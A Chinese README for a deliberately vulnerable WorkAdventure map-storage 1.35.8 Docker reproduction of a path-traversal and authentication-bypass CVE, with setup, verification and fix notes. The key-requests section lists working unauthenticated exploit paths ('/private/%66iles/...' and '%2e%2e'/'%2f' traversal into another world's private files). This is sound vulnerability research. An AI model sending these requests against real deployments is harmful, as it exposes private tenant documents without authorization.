# workadventure_map-storage 1.35.8 —— 复现镜像 + CVE-2026-157911 复现交付

本目录是交付根目录。包含一个基于上游 `workadventure/workadventure` **git tag `v1.35.8`** 真实源码的
map-storage 复现环境（`role=repro`，Node 24 + `tsx ./src/index.ts` 跑的是 map-storage 本体）与一条漏洞
复现三件套（PoC / PCAP / 报告）：

- `CVE-2026-157911`（CWE-22，CVSS 3.1 **7.5 HIGH**）：map-storage 的 `proxyFiles()` 在 `mapPath()` **之前**
  用 `decodeURIComponent(req.path)` 整体解码，且 JWT 门只挂在 Express 路由 `/private/files/{*splat}` 上，
  兜底中间件 `app.use(proxyFiles(fileSystem))` 无鉴权。Express 路由按**未解码**的路径匹配，因此
  `/private/%66iles/...` 不命中被保护的路由而落到兜底路由；解码后的 `..` 又被
  `path.normalize(domain + "/" + filePath)` 折叠掉，`DiskFileSystem` 的 `..` 检查失效 —— 未认证攻击者可读
  当前 world 的私有文档，也可用 `..%2e` / `%2f` 穿越到**另一个 world 的 `private/files/`**。
  - 受影响：WorkAdventure < 1.36.0；修复：`v1.36.0`（`decodeStoragePath()` 逐段解码并拒绝 `..`/编码分隔符、
    `isPrivatePath()` 让无鉴权路由拒绝 `private/`、`mapPathUsingDomain()` 校验规范化后仍在 domain 目录内、
    `VerifyJwt.ts` 校验 token 的 world 归属）。
- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-157911.md`
- PoC：`poc/cve-2026-157911.py`
- 证据：`evidence/CVE-2026-157911.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/CVE-2026-157911-nvd-candidates.md`（NVD/CVE.org 扩展检索：命中 1 / 候选 0 / 已选 0，
  唯一命中是种子自身；通道 `api+cveorg`）
- 镜像 tar：项目根顶层 `*.tar`（校验以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）

## 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157911 | PASS | 70 | evidence/CVE-2026-157911.pcap | poc/cve-2026-157911.py | REPORT-CVE-2026-157911.md | unauthenticated GET /private/%66iles/<own private> -> 200 with world-a private doc and GET /x/%2e%2e/%2e%2e/victim-world.example/private/files/passport-7c9d2e1a-5b3f-4a6e-8c0d-1f2e3a4b5c6d.txt -> 200 with victim-world private doc (control: GET /private/files/<same file> without token -> 403) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准；不要依赖 .tar.sha256）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.35.8$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `workadventure-map-storage:1.35.8` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 启动（一键环境）

```bash
docker run -d --name wa-repro -p 127.0.0.1:18080:3000 "$IMG"
# 等就绪（下面 --wait 方式等价于轮询 /ping）：
until curl --noproxy '*' -fsS http://127.0.0.1:18080/ping >/dev/null; do sleep 1; done; echo ready
curl --noproxy '*' http://127.0.0.1:18080/ping        # -> pong
# 用 -P 时每次端口不同，必须 docker port wa-repro 现查；访问宿主端口一律带 --noproxy '*'
```

- 容器内监听：**3000**（HTTP，map-storage）与 **50053**（gRPC，未在本次复现中使用）。
- `-p 127.0.0.1:18080:3000` 只发布到宿主回环；`-P` 会发布到宿主所有接口（见「安全声明」）。
- 镜像内固定环境变量（见 Dockerfile ENV）：
  - `STORAGE_DIRECTORY=/maps`、`USE_DOMAIN_NAME_IN_PATH=true`（多 world 共享存储根，每 world 一个目录）
  - `API_URL=http://127.0.0.1:8080`、`PUSHER_URL=http://127.0.0.1:8080`（env 校验必填的占位值，漏洞路径不依赖）
  - `MAP_STORAGE_API_TOKEN=repro-api-token`（上传/管理 API 的 Bearer token；本次复现未使用）
  - `SECRET_KEY=repro-jwt-secret-key-1.35.8`（`/private/files` JWT 的 HS256 校验密钥；镜像内没有任何合法 token）
  - `ENABLE_WEB_HOOK=false`

### 镜像里的受控存储树（`/maps`）

| 路径 | 内容 / 作用 |
|---|---|
| `/maps/world-a.example/public.txt` | 公开资源 `PUBLIC-ASSET-OF-WORLD-A`（对照 C1） |
| `/maps/world-a.example/private/files/handbook-0b8e3b9e-4f0a-4c1e-9d5b-2a6f1c7e8d90.txt` | 当前 world 的私有文档（JWT 门后；对照 C2 / 触发 T1） |
| `/maps/victim-world.example/private/files/passport-7c9d2e1a-5b3f-4a6e-8c0d-1f2e3a4b5c6d.txt` | **另一个 world** 的私有文档（触发 T2/T3） |

## 一键验证

```bash
python3 poc/cve-2026-157911.py --target http://127.0.0.1:18080
# 末行应为：REPRO_VERDICT: PASS ...（6 项检查：C0 /ping、C1 公开文件、C2/C2b JWT 门 403、T1/T2/T3 触发 200）

# 带抓包 + nonce 绑定 + 回写 MANIFEST 的严格验证（需要 dumpcap 权限）：
bash <kit>/scripts/repro-verify.sh poc/cve-2026-157911.py --target http://127.0.0.1:18080 \
     --cve CVE-2026-157911 --capture-port 18080 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

关键请求（全部**不带任何凭据**，`Host: world-a.example`）：

```
对照  GET /private/files/handbook-0b8e….txt                                   -> 403 Forbidden（verifyJWT）
触发  GET /private/%66iles/handbook-0b8e….txt                                 -> 200 当前 world 私有文档
触发  GET /x/%2e%2e/%2e%2e/victim-world.example/private/files/passport-7c9d….txt -> 200 另一个 world 的私有文档
触发  GET /x%2f..%2f..%2fvictim-world.example%2fprivate%2ffiles%2fpassport-7c9d….txt -> 200 同上
```

## 默认凭据

- 漏洞路径**不需要**任何凭据。
- 镜像里只有占位凭据：`MAP_STORAGE_API_TOKEN=repro-api-token`（上传/管理 API Bearer）、
  `SECRET_KEY=repro-jwt-secret-key-1.35.8`（`/private/files` JWT HS256 密钥，镜像内无任何合法 token）。
- 未启用 Basic/Digest/Bearer 的 `passport` 管理认证（`ENABLE_*_AUTHENTICATION` 均未设置），因此 `/upload`、
  `/delete`、`/move`、`/copy`、`/validate`、`/download` 等管理端点未在本次验证中使用，也未做漏洞测试。

## 已知现象（不是坏了）

- **启动约 10-15 秒**：`npm run start` 用 `tsx` 现场编译 TypeScript，日志出现
  `Application is running on port 3000` / `gRPC port is 50053` 后才可访问。
- **没有前端 UI**：与上游 Dockerfile 相比省略了 vite 构建，镜像内没有 `dist-ui`，`/ui` 不可用。
  这与文件下发漏洞无关（上游 `dist-ui` 存在时才挂载 `/ui`）。
- **`/ping` 与 `/health/live` 返回 `pong`/`ok`**；`S3HealthCheck` 只在配置了 `AWS_BUCKET` 时启用，本镜像未配。
- **`curl` 会折叠 `%2e%2e`**：`curl` 处理 URL 时把 `%2e%2e` 当作 `..` 做点段压缩，直接用 `curl` 打遍历 URL 会
  得到不同路径（如被规范化成 `/victim-world.example/...` 后 404）。PoC 用 Python `http.client` 原样发送路径；
  手工用 `curl` 请加 `--path-as-is`。
- `/private/files/...` 无 token 时返回 **403**，响应体是 `src-ui/error.html` 的 `Forbidden` 页面（116 字节）。
- 存储根目录属 `node` 用户；容器以 `node` 运行。`/maps` 里没有缓存/索引文件，`GET /maps` 等未测试。

## 安全声明

- 这是**故意脆弱的复现环境**：含真实漏洞（未授权文件读取）与占位弱凭据（`repro-api-token` 等）。
- **严禁暴露到公网或不可信网络**；默认用 `-p 127.0.0.1:<端口>:3000` 只绑回环。`-P` 会发布到宿主所有接口。
- 容器不需要 `--privileged`/`--cap-add`/`--device`/`--network host`；不要挂载宿主敏感目录。

## 这个环境不展示什么（边界）

- 只展示 `USE_DOMAIN_NAME_IN_PATH=true`（多 world 共享存储根）下的完整利用链。`false`（单 world、存储根即
  world 目录）时：`/private/%66iles/...` 的路由绕过仍成立（实测 200），但 `..` 穿越会被
  `DiskFileSystem.getFullPath()` 的 `..` 检查拦下（实测 500）——详见报告 §2。
- 未覆盖 S3 后端（`S3FileSystem`）、gRPC（50053）、上传/管理 API、前端 UI、JWT 门的其他绕过形态。
- 未持有合法 JWT，未验证「带合法 token」路径的行为。
- 与真实部署的差异：`API_URL`/`PUSHER_URL` 是占位 URL；`SECRET_KEY` 是占位值；存储内容是预置测试文件树。
- 修复版对照（v1.36.0，镜像 `sha256:6e4812c68693dce6f07e27fd969a655c4aaf5a4e3e7a1f08868bf5521b8ff758`）只用于
  对照验证（T1 404、T2/T3 400、同一 PoC 判 FAIL），**不在本交付目录中**。可用归档在同级
  `workadventure_1.35.8_build/docker/build.sh` 的构建材料（`--build-arg SRC=wa-src-1.36.0`）重新构建。

## 复现/重建构建材料

镜像由归档在同级 `workadventure_1.35.8_build/docker/` 的 `Dockerfile` + `build.sh` + 上游源码树
（`wa-src-1.35.8`、`wa-src-1.36.0`）+ `storage/` 构建：

```bash
cd ../workadventure_1.35.8_build/docker
IMAGE_PREFIX=<命名空间> ./build.sh          # 1.35.8（交付）与 1.36.0（修复对照）两个镜像
```

构建方法与上游 `map-storage/Dockerfile` 一致（`messages` 的 ts-proto 生成单独一个 stage，
`npm ci --workspace map-storage`，`tsx ./src/index.ts`）；差异只有：省略 vite 前端构建、不装 git/curl、
把 `storage/` 烧进 `/maps`、以及为可复现性在 ENV 里给了 `API_URL`/`PUSHER_URL`/`SECRET_KEY` 等占位值。
